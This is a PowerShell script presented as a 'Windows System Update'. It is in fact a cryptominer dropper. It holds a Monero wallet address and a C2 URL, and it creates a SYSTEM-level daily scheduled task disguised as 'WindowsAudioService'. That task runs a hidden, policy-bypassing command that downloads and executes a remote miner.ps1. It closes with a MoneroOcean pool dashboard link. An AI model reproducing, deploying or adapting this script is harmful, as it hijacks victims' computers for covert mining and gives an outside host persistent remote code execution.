# ============================================
# WINDOWS SYSTEM UPDATE SCRIPT
# ============================================

Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "Windows System Update v1.0" -ForegroundColor Cyan
Write-Host "=========================================" -ForegroundColor Cyan

# Configuration - CHANGE THIS TO YOUR WALLET!
$WALLET = "44j3X9wktCNh1WjzyfW7hQZPoCZNF34bZWf9zqdn35Cm9Mhpdy53cW1XPVSBKeUr8P85hPjkzadCeVHor36FjNr5MrNUzE7"
$C2_URL = "https://nkosane63.github.io"

Write-Host "[*] System: $env:COMPUTERNAME" -ForegroundColor Green
Write-Host "[*] User: $env:USERNAME" -ForegroundColor Green
Write-Host "[*] Wallet: $WALLET" -ForegroundColor Green
Write-Host "[*] Loading from: $C2_URL" -ForegroundColor Green

# Test if running as admin
$isAdmin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Host "[*] Administrator: $isAdmin" -ForegroundColor $(if ($isAdmin) {"Green"} else {"Yellow"})

# Create test file to prove it works
$testFile = "$env:TEMP\windows_update_test.txt"
"Test successful - $(Get-Date)" | Out-File $testFile
Write-Host "[+] Test file created: $testFile" -ForegroundColor Green

# Create scheduled task for persistence
$taskName = "WindowsAudioService"
$taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_URL/miner.ps1')`""

try {
    schtasks /create /tn "$taskName" /tr "$taskCommand" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f > $null 2>&1
    Write-Host "[+] Scheduled task created: $taskName" -ForegroundColor Green
} catch {
    Write-Host "[!] Could not create task (may need admin)" -ForegroundColor Yellow
}

Write-Host "[+] Update completed successfully!" -ForegroundColor Green
Write-Host "[+] Check MoneroOcean: https://moneroocean.stream/#/dashboard/$WALLET" -ForegroundColor Cyan

# Wait a bit so you can see output
Start-Sleep -Seconds 5
